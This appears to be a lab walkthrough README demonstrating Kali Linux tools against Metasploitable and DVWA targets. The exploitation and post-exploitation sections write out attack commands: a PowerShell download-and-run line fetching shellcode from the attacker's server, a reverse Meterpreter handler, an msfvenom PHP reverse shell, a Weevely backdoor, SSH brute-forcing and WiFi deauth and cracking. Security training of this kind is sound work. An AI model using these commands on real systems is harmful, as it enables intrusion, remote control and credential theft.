 ## KALI TOOLS:

### 1: INFORMATION GATHERING


_1.1: NMAP_

Nmap (“Network Mapper”) is an open source tool for network exploration and security auditing. It is designed to rapidly scan large networks, although it works fine against single hosts.

N-map uses raw IP packets in novel ways to determine what hosts are available on the network, what services (application name and version) those hosts are offering, what operating systems (and OS versions) they are running, what type of packet filters/firewalls are in use, and dozens of other characteristics.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/dc63ed13-367e-456f-9846-f9e45553b947)

_**-sV: This flag represents version, flag which will put forward the version of the software running in the specific port.**_


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/eb4af3c4-c248-4e06-a4ec-1ff9edc9c6d0)

_**-p: Displays the actual version of a specific port.**_




### _1.2: Maltego_

Maltego is a data visualization tool used for link analysis and data mining. It helps in mapping relationships between entities on the internet.
Maltego does the following operations:

•	Visualizes relationships between people, groups, websites, etc.


•	Gathers information from various sources and APIs.


•	Provides an intuitive interface for data representation.






_**1.2.1: Starting an investigation**_

* The easiest way to start a new investigation is by using Machines in Maltego. These Machines are automated sequences of Transforms in Maltego that allow users to run multiple queries or operations with a single click.

* Transforms in Maltego are operations or functions that retrieve, manipulate, or query data from various sources or APIs to create visual representations within the Maltego interface.


* To begin, click on the “Machines” tab at the top of the Maltego window.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/bb71b44e-7e90-48dc-9049-dd81005fae29)


_Next, select “Run Machine” to select the Machine you want to run._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/4bf904e6-d71b-4227-b52c-adb424ce47ed)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/51ef7349-7bc0-4356-8078-b7d5bc9bbb41)

Choose “Company Stalker” and click “Next.” 

This Machine aims to locate email addresses associated with a domain, map these to corresponding social media profiles, and finally, attempt to retrieve or analyze any related metadata.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/89b6e73e-d9e5-4680-9891-6863f3ec4420)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/adc9a2f9-82c9-4da2-8245-d3fd4351131d)




_1.3 LEGION:_


* It is a comprehensive security toolset specifically developed for pentesting purposes.


* Legion is not only a single tool but rather a collection of various security tools and scripts that are packaged together to facilitate penetration testing, vulnerability analysis, and security assessments.


* It's often used by security professionals and ethical hackers to identify weaknesses in systems and networks, helping organizations improve their security posture by addressing these vulnerabilities.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/6ca30319-9f2f-493a-9d8c-b44a49584366)

Enter the ip of the the vulnerable machine in the field. And make sure the connection b/w the device and the vulnerable device is active.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/6b28acc6-d5ef-4c64-8afc-5d2241b903e4)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/59a9dffd-4ca6-4dbb-b59e-943c9cc1857b)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/ae37fa09-9b1d-4fc9-8fe8-5cb0ae4c6948)


_In the above screenshot the active ports and protocols associated with the ports are displayed._


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/97a9200a-cc37-43a6-8c00-6528b334aa51)


_The result section (script) contains the exploit associated with the port which can be viewed in the screenshot._



### **2 : Vulnerability Scanning**

_**2.1 Nikto Tool:**_

Nikto is a popular open-source web server scanner that helps identify potential security vulnerabilities on web servers. It's designed to perform comprehensive tests on web servers to discover common issues and misconfigurations that could be exploited by attackers.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/0e4b77af-d228-44be-b3fb-0cabb1fa8bd5)


_To test the https secure website, we need to add the flag -ssl and to export the scan result we need to add -o flag._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/5ad925ef-3a1d-47ce-b5f9-43da8c6dae61)


### **2.2 Nmap Scripting Engine (NSE):**

* The Nmap Scripting Engine (NSE) is a powerful component of the Nmap (Network Mapper) tool that allows users to automate a variety of tasks during network exploration and security scanning. 

* NSE is designed to extend the functionality of Nmap by enabling users to run scripts to perform tasks beyond traditional port scanning. These scripts can be used to gather additional information about target systems, detect vulnerabilities, or even automate exploitation. 


_Nmap script scan can be done by adding -sC flag to the nmap command._


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/352f167a-30a5-4ba9-80b2-a0413350442a)

_We Can check specify scripts for the service by adding flag --script <script-name>_


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/0961dc9f-0625-4b9e-9115-892c6dd20da2)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/bfbb230a-9407-4a63-9a71-fb15f1e3ed54)



### **3.Web Application Analysis:**

**3.1 Gobuster: Web Crawler and Directory Enumeration**

* Gobuster is an open-source tool designed for scanning web applications to discover hidden files and directories. 

* It is commonly used in penetration testing and ethical hacking activities to identify potential vulnerabilities in web servers. 

* Gobuster works by sending HTTP requests to a target server and analyzing the responses to determine the existence of directories or files that may not be directly accessible through the web interface.


_gobuster command format: gobuster dir -u <target-machine-ip> -w <wordlist-location>_


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/6159c623-e612-4287-bb13-640629c94103)


**3.2 Burpsuite:**

Burp Suite is an integrated platform for performing security testing of web applications. Its various tools work seamlessly together to support the entire testing process, from initial mapping and analysis of an application’s attack surface, through to finding and exploiting security vulnerabilities.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/4889eb09-1f42-4b90-a4c4-2caef5cd08d3)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/843c9a6b-5c97-410c-939f-e5b52f178526)

_Make sure to enable proxy_

**_And we can see that the email and password is displayed in the burpsuite window_**




_**3.3 Whatweb:**_

WhatWeb identifies websites. It recognises web technologies including content management systems (CMS), blogging platforms, statistic/analytics packages, JavaScript libraries, web servers, and embedded devices.

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/affcc77a-ca6a-450f-8b19-28c2322bd0cc)


_**4 SQLMAP:**_

SQLMap is an extremely useful tool for penetration testing and security assessments, especially for identifying and exploiting SQL injection vulnerabilities in web applications.

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/23120b91-6bdb-4653-a071-8884ae251d63)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/43cc41aa-e4e3-423d-a487-c5ce50d57b4a)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/53d1ab9a-f255-4a6e-a106-5d034580faa4)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/58feadaa-e8fc-49a4-99b5-48839408270c)


For this Demonstration Metasploitable DVWA Server has been hosted and in the SQL Injection Field from where we are going to extract the entire Database Table entries with the current cookies logined as admin/password credentials.


### **5. Password Attacks:**

### _**5.1 Hash Identifier**_

It used to identify the type of hashes that is given as input further based on the hash information we can crack hash using any other tools.

We are going to use the following password and we get the respective hash.
String: 12345678
MD5 hash : 25d55ad283aa400af464c76d713c07ad


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/c9862f3c-d65a-43ef-809c-3ad4debef1f7)


**_5.2 Hashcat_**

It is tool that is used for cracking the password hashes

Suppose we have a password that is encrypted by md5 hash: 

`25d55ad283aa400af464c76d713c07ad`


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/20a486f5-c724-4783-bfa4-d02b09c70dcf)

_the output of the password.txt is stored under cracked2.txt._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/0f368a35-2e60-43ea-9c66-2c8543e47cd6)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/bbc4adaa-f8c9-4c01-83fe-d03dbc15c682)

Here we can see that it showing that the password is cracked now if we try to read the output file by **_sudo cat cracked2.txt_**


5.3 Medussa

* Medusa is a modular, speedy, and parallel, login brute-forcer. 

* It is a very powerful and lightweight tool. Medusa tool is used to brute-force credentials in as many protocols as possible which eventually lead to remote code execution.

**_Before implementing medusa we are going to create a new user 'test' and then start the ssh service_**

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/ff85531b-2e83-48af-a7cd-00fc7150a3b0)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/87fa217d-f4ba-4145-b1ba-107bbe67734b)

**_This is command used here -h specify the host -u for username -P for password list -M for specifying the service -n to specify the port and we can see here that the password is 12345678_**


### **6. Wireless Attacks**

**_6.1 Wifite_**

Wifite is a Python script used for automated wireless auditing and cracking of WEP, WPA, and WPS encrypted networks. It streamlines the process of scanning and attacking wireless networks by automating tasks like capturing handshakes and performing dictionary or brute-force attacks on password security.

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/9e2869db-9e86-4212-9f20-e632b56aed09)

The Above command will list all the wireless devices we need to choose the device and it performs deauth attack on the clients then captures the handshake and try to crack the password by brute force method.


**_6.2 Aircrack-ng_**


* Aircrack-ng is a powerful suite of tools for assessing and cracking Wi-Fi security. It includes utilities for capturing wireless packets, analyzing WEP and WPA/WPA2 handshakes, and performing dictionary or brute-force attacks to recover Wi-Fi passwords. 

* Aircrack-ng is widely used by security professionals and ethical hackers to test the vulnerability of wireless networks, helping improve their security.

* First step is to change the wireless adapter to monitor mode, type the following command: **_airmon-ng start wlan0 _**

* To list all the available networks, type the following command: airodump-ng

* It displays wifi with BSSID Channel Number, etc. We can select any BSSID and we can monitor it by typing the command: 

**_airodump-ng -c 10 --bssid of the network -w interface name_**

* It shows the information about the station that is connected to us can send the deauthentication codes and capture the handshake. 

* For sending the deauthentication following the command: **_aireplay-ng -0 2 -a _STATION BSSID_ -c _NETWORK BSSID_ wireless interface._ **

It waits and capture the packet and using the .pcap file we can crack the password.


**_6.3 Reaver_**

* Reaver is a command-line tool designed for brute-force attacks on Wi-Fi Protected Setup (WPS) enabled routers. It exploits vulnerabilities in the WPS protocol to recover the router's WPA/WPA2 passphrase. 

* Reaver automates the process by attempting numerous PIN combinations, making it effective against routers with weak or default WPS PINs.

_To list all the available networks, type the following command: _

`sudo airodump-ng wlan0mon`

From the list of Available devices, Choose and Device with BSSID and we give the input to the reaver and tries to brute force the password.

`sudo reaver -i wlan0mon -b 7C:45:D0:0B:60:E8 -v` this command will bruteforce password.



 ### **7. Reverse Engineering:**

**_7.1 NASM_**

* NASM stands for Netwide Assembler. 

* It's a popular assembler for the x86 architecture used in many Unix-like operating systems, including Linux.

* NASM take assembly language code, which is a low-level programming language that closely maps to machine code, and convert it into machine code or object code that a computer's processor can understand and execute.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/e0329a9e-7442-4b5a-88a9-9e299c637721)

we have created a sample assembly language code that prints `hello world` when executed.
the program will be stored by the format `.asm`


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/a4602668-cf72-469a-8d31-e1624c277be8)


_Execution:_

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/892e4a7d-c246-43a1-ae30-505c031155f8)

_We have used NASM to assemble the code and create an executable file and then run the generated executable._

_We will get the output as Hello, World!_

**For reverse engineering purpose we can use tools like objdump or radare2 to get the generated binary.**

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/71384295-b303-4853-a60d-40417a0366c0)


**7.2 Radare2:**

* Radare2 is an open-source framework for reverse engineering and binary analysis. 

* It provides a comprehensive set of tools for examining, analyzing, and understanding binary files.

* Utilities available in Radare2 are mentioned below:

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/6be24ab7-e599-47a6-bffb-b7493818bdd7)

`rasm2 -d <hexadecimal>`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/f2f007d1-8360-49a1-ae40-9f2d0fca62b2)


_option -d_, disassemble from hexpair bytes. 

*For example, 90 corresponds to a nop operation.
*And if we want to retrieve the hexadecimal code of an instruction;
*`rasm2 "<instruction>"`

_Create a simple c program for analysing the working of radare2._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/1fe3ec5a-6100-4280-b2ed-3ffa2bd13880)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/adf92f4b-08f2-4164-9490-48472b36fc30)


**_Disassembling the Binary_**

At this point, analyze the whole code:
`aa (Analyze All)`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/a34dec96-b595-4262-9207-6a77ded31158)


**_7.3 CLANG:_**

* Clang is not specifically a Kali Linux tool, but rather a C language compiler and toolchain developed as part of the LLVM (Low-Level Virtual Machine) project.

* Clang serves as a C, C++, and Objective-C compiler. It's known for its efficiency, fast compilation times, and its focus on providing useful and descriptive error messages.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/965a9064-d40b-4d28-8679-ef742c75f5d4)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/442f6caf-9116-452b-97d3-eb84aab04c89)

`Optimization: Clang offers various optimization options (-O1, -O2, -O3) to enhance code performance.`

`-Wall: Enables almost all common compiler warnings.`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/73c1260b-bdec-4984-aa86-ddc34a722b29)

`-Werror: Treats all warnings as errors, halting compilation when any warning is encountered`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/293ea569-976d-4698-8d96-f5caba5c0382)

`Specific Warning Control: Clang allows enabling or disabling specific warnings using -W or -Wno followed by the warning name or category.`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/5dbd0c83-226f-4d98-b91f-a36928b2a662)

_Target Architecture Options:_

`-march: Specifies the target architecture for which to generate code.`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/7d75afd5-bba6-43ae-acea-e15076cca6ce)


### **8.Exploitation tools**

**_8.1 Metasploit_**

* Metasploit is an open-source penetration testing framework that allows security professionals and ethical hackers to test the security of systems and networks.

* It's widely used for developing, testing, and executing exploit code against a remote target machine.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/9dac07e0-5ed8-481e-8408-2c98bf33576f)

Enter `msfconsole` command to start the metasploit

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/d39ba2c3-af74-45d2-bf28-3ebd88ccf164)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/a30c1e10-6dbc-4bf9-948c-8e9c8d89ceb0)

_After starting the metasploit search the required service according to its version number._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/f47fc3ad-03fe-4f2c-8b9c-28c2a27ac003)
 
_enter the command use 0 to utilize the backdoor exploit._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/6870b49a-ff42-4bd6-a713-c49826415913)

**The RPORT is 21 by default (FTP) now we have to set the RHOSTS to the IP of the victim system**

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/21c135b4-9aab-4531-b59a-ed2ea8291f2f)

`As we can see we spawned the root shell.`


**_8.2 Searchsploit:_**

* SearchSploit is a command-line search tool for Exploit-DB that allows us to take copy of the Exploit Database.

* SearchSploit is very useful for security assessments when there’s no Internet access because it gives the power to perform detailed offline searches for exploits in the saved Exploit-DB.

* **If suppose we are taking the vulnerable machine here i.e 192.168.1.102 we get the info about the services that are running on the port here take port 21 we can see that the service running on the port 21 is vsftpd 2.3.4 .**


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/a703a3b9-3a4c-46a4-95be-5a7a334fdc07)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/1308f0e3-3703-48ba-94fd-bad7215650aa)


So we can see that vsftpd 2.3.4 is vulnerable to Backdoor command execution


**_8.3 Social Engineering Toolkit_**

* The Social-Engineer Toolkit (SET) is an open-source penetration testing framework designed for social engineering.

* SET has a number of custom attack vectors that allow you to make a believable attack in a fraction of time.

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/83a9a631-1e54-4f3c-87b8-07419c73e53f)

`Type “1” → Enter. A submenu will open`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/1dd55f72-dbe5-4438-bab3-ab7416eb24cd)

1. The Spear-phishing module allows you to specially craft email messages and send them to your targeted victims with attached.

1. FileFormatmalicious payloads. For example, sending malicious PDF document which if the victim opens, it will compromise the system.

1. The first one is letting SET do everything for you (option 1), the second one is to create your own FileFormat payload and use it in your own attack.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/86187dc3-d398-4a7b-83aa-d1a3188bec60)

`Choose the necessary options depending on the attacks.`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/1714a088-3cbd-4717-a4f2-a5c527617483)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/8adacb62-76ca-4eaa-b5f9-12c5f17cea3f)


**9.Sniffing & Spoofing:**

**9.1 Wireshark**

* Wireshark is a popular network protocol analyser. It's a powerful tool used for capturing and analysing network traffic in real-time.

* Wireshark captures packets from a network interface and displays them in a user-friendly format, allowing users to inspect and analyse the data flowing over a network.

* It can capture packets in real-time from networks, displaying detailed information about each packet, such as source and destination addresses, protocols used, and packet contents.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/54460816-2f7f-4f9f-933f-e1e72a72cea1)


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/054e7eb4-8938-4648-adb1-760e481b59d8)

_Wireshark tool let us to choose the appropriate interface based on various scenarios._
_Here the loopback interface is the process of capturing the traffic from the system itself._

_The filter section allows us to filter the captured traffic with respect to various protocols (ex http)._

_The shark fin symbol when clicked, starts capturing the traffic based on interface._

_From the captured traffic we can identify the source address, destination address, packet size etc._

_Wireshark is widely used by network administrators, security professionals, developers, and anyone needing to troubleshoot or analyze network traffic. It's valuable._


**9.2 TCPdump**

tcpdump is a powerful command-line packet analyzer. It allows users to capture and display network packets on a network interface.

`To capture packets on a specific interface:`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/340d2751-2925-48e4-9640-90bc0388ba4a)

`To save captured packets to a file:`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/8cbbd6c8-f030-4d68-b226-21407b2f68c3)

`Display Captured Packets from a File:`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/d3ff036b-9ddb-46a0-9ede-7fc12bf86257)

`Filtering by Port:`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/3fc5791f-3a75-46dc-91ad-0b260d91db31)

`Filtering by Host:`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/a01e2895-0c02-4c9a-bb82-6fcb3346cbed)


**_9.3 MAC changer_**

MAC Changer is an utility that makes the maniputation of MAC addresses of network interfaces easier.

It's often employed for privacy, security, or testing purposes as altering the MAC address can help in avoiding tracking or bypassing certain network restrictions.


`Viewing Current MAC Address:`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/8ded3a3b-2911-48e1-b403-d32286a89841)

`Random MAC Address:`
To generate and assign a random MAC address to an interface

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/c3fbf799-a681-439a-bbdc-2f988dc075b2)

`Specific MAC Address:`
To set a specific MAC address for an interface

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/f9dad599-a0de-4875-8abe-cb11b20c76b2)

`Reset to Original MAC:`
To reset the MAC address of an interface to its original:

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/7bdc836e-4326-4f26-9f6d-c2bf2c95a991)


### **10.Post Exploitation tools:**

**_10.1 Powersploit_**

PowerSploit is a collection of PowerShell scripts that aid penetration testers and red teamers in various post-exploitation activities on Windows systems.

`Start PowerSploit`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/6b09880a-0194-4ea4-aa92-b15221236bd5)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/2fb2cdaf-e023-41af-96ca-13dd3d841c51)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/812ba177-e0f5-413e-adf0-8c38bd36882b)

_We will be using a script from the CodeExecution directory called Invoke-Shellcode._


`Start a Web Server`

For this next step, we need to start a web server on our Kali system to serve up our PowerSploit commands to the victim machine.

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/64c566b5-a579-4ed8-a9ff-64a224498186)

Now, we have a web server started in the PowerSploit directory. This means that anyone who accesses that web server will have access to that directory on our Kali system.

`Start PowerSploit on the Victim`

Start PowerShell on the victim system by going to the Start menu and typing PowerShell in the search window.

`Open a Browser & Navigate to Our Web Server on Kali:`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/a4d54af0-b270-4154-b5f4-20a165457304)

_As we can see, all the PowerSploit scripts are available on our web server for downloading to the victim._

`Start a Multi/Handler in Kali`

We will need a multi/handler on the Kali system to receive the communication with the Meterpreter from the target system. Start the Metasploit console by typing: msfconsole.

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/c825298a-de6e-418e-9320-b1da6741e271)

_As we can see in the screenshot above, we now have a handler awaiting a connection from the victim system._


`Download the powersploit script from the kali system via the http server:`

**command:** **IEX(New-Object Net.WebClient).DownloadString ("http://192.168.1.101:8000/CodeExecution/Invoke-Shellcode.ps1 ")**

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/d06fcf19-52d2-40a8-9e6a-429a55312fb3)

`And then invoke the shellcode:`
**Invoke-Shellcode -Payload windows/meterpreter/reverse_http -lhost 192.168.1.101 -lport 4444** 

After invoking the shell, check whether the session has been opened in the kali.


**_10.2 Weevely_**

Weevely is a command-line web shell used for penetration testing and ethical hacking purposes. It's a tool included in Kali Linux and is designed to provide remote access to web servers by creating a backdoor.

**_Generate a Backdoor_**

command: `weevely generate <password> <output_file.php>`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/8bedc7cf-5f9a-4be6-8606-9262c8ecf4db)

The shell.php will be stored in the current directory

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/3a925811-109f-480b-acc5-94fe65a37a0f)

**_Upload the Backdoor_**

_To test the backdoor, upload the file “shell.php” to the DVWA._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/a5ea0d3b-f35e-4542-8317-1450d78d8cdd)

_execute the file by typing the command weevely, then the exact URL of the location of the backdoor followed by the password._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/75623a9f-f529-4498-891a-206616c233ce)

Enter sys_info, then we get

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/b097a9fd-b5f1-47ce-8f54-dc3e506b39a3)

**_10.3 Proxychain4:_**

* Proxychains is a tool used for routing traffic through a chain of proxy servers. 

* It enables users to run network applications through a series of proxies to conceal the origin of the traffic and bypass network restrictions.

* Install tor in kali by entering the command `sudo apt-get install tor`

_Modify the configuration file /etc/proxychains.conf to specify the proxy servers you want to use. The proxy addresses and port numbers can be added in the format:_

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/dacbc75e-ba4e-4c1e-9ef2-aa92906e2490)

After modifying the .conf file close the terminal and restart the tor services


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/3ed6b038-2d33-4a9f-9b6f-cb3f8962e575)

Then test the proxy by entering the command `proxychains firefox ‘website’.`
**As we can see below the ip and location has been changed from india to Miami united states**

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/962241c5-8263-44eb-8076-0db4a7a372c5)


### **12.Reporting tools:**

**_12.1 Recordmydesktop_**

* RecordMyDesktop is a screen recording application commonly used in Linux distributions, including Kali Linux, to capture the desktop screen activity.

* It allows users to record a video of their desktop sessions, which can be useful for creating tutorials, demonstrations, or documenting specific tasks.

`Recordmydesktop`

_This command starts the recording process. After executing this command, RecordMyDesktop will prompt you to select the area of the screen we want to record._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/480ef905-4c87-4e0d-a7ff-444bd829c566)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/d87d0a69-7fce-4a4f-a26e-167b3102af4f)


**_12.2 pipal:_**

Pipal is a password analysis and research tool used to analyze password lists and patterns, providing insights into password security and helping identify common or weak passwords.

Create a textfile (wordlist.txt) which contains various variations of passwords.

**_And we obtain the analysis of the passwords that are present in the wordfile.txt._**

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/7d28389d-f5d2-40ec-bb67-4f7330d24a0e)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/1efe601b-4ce9-4cdd-ac04-a62286d449c6)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/c02b450d-7bda-42df-812a-02d679ad2f3c)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/7a5370e3-022a-4592-9a6f-68979254383a)


**_12.3 Cutycapt:_**

Cutycapt is a command-line utility that captures web pages and renders them into various image formats using the WebKit rendering engine.

It's useful for taking screenshots of web pages, including those with dynamic content or JavaScript elements.

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/b11a6be7-6719-4c23-a226-27363a058a3c)

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/930ed4d6-c26f-4896-a70a-a44748b7f750)

**The image will stored under the name goo.png in the current directory**
**We can specify fileformats like pdf, jpg, jpeg etc**

`Similarly we can specify the dimension as per our need.`

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/2a065299-a513-4b39-9173-a67ab6253e7e)


### **13. Social Engineering tools:**

**_13.1 MSF payload generator_**

* Msfvenom is a versatile command-line tool in the Metasploit Framework used for generating customized payloads and shellcode. 

* It allows security professionals to create malicious executables or scripts tailored to exploit specific vulnerabilities. Msfvenom supports various output formats and platforms, enabling the creation of payloads suitable for diverse scenarios, such as remote code execution or privilege escalation during penetration testing and ethical hacking activities.

* For this Demonstration, there is a file Upload Vulnerability in Metasploitable DVWA Server, we are going to create a custom payload and upload into the Server and gain meterpreter reverse tcp shell.


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/86919288-4512-41e0-8c33-8d49de67ba44)


`msfvenom -l payloads` this command will list the total available payloads.


Since the Complete DVWA Website is php format, we are going to use php meterpreter reverse tcp shell, the below command will generate payload.

`msfvenom -p php/meterpreter/reverse_tcp lhost=10.11.137.237 lport=9000 > exploit.php`


open `msfconsole` and use _exploit/multi/handler_

open show options and set the `LHOST` and `LPORT`

Set the Payload to payload/php/meterpreter/reverse_tcp by typing the command `set payload payload/php/meterpreter/reverse_tcp `


![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/451e7114-bba9-4e18-8973-91ac561e0a7b)


_Once the handler is running navigate to File Upload Vulnerability webpage and upload the payload, once uploaded location of the payload is displayed, Copy the location and type in the url in the search column to run the exploit._

![image](https://github.com/adithya-9801/Cyberlab/assets/103358857/416fc025-4155-43c0-a275-a8585f0dfde1)



### **11. Forensics Tool**

**_11.1 Scalpel_**


* Scalpel is a file carving and data recovery tool used in forensics and data recovery. 

* It works by identifying specific file headers and footers and carving out files based on these signatures from a larger data set, even if the file system structure is damaged or missing.

* Scalpel is used in data recovery and forensics when the file system is damaged, corrupted, or missing.

* It operates by scanning the raw data of a disk or disk image for specific file headers and footers, even if the file system information is unavailable.

* Users can define their own file signatures or use predefined ones to recover specific file types like images, documents, etc.

* Scalpel extracts these files and organizes them based on the identified file types.


**_11.2 Binwalk_**

* Binwalk is a tool used for analyzing and extracting firmware images, file systems, and various embedded file formats. 

* It's particularly useful in identifying and extracting files or code embedded within other files, such as firmware images or binary executables.

* Binwalk is commonly used in analyzing and extracting firmware images and embedded systems.

* It scans files for known file signatures, compression, and encryption algorithms to identify embedded files or data

* It supports various file formats like ZIP, JPEG, PNG, etc., and can search for common headers/signatures of these formats within other files.


**_11.3 Bulk_extractor_**

* Bulk_extractor is a forensic tool designed to extract valuable information such as email addresses, credit card numbers, and other kinds of information from digital media quickly. 


* It scans through files and disk images to identify and extract specific data patterns without relying on file system structures.

* Bulk_extractor is utilized for quickly scanning disk images or files to extract specific types of information.

* It identifies and extracts various types of sensitive information like email addresses, credit card numbers, URLs, etc.

*  It generates reports highlighting the discovered data patterns, making it easier for forensic investigators to locate relevant information.


























































































































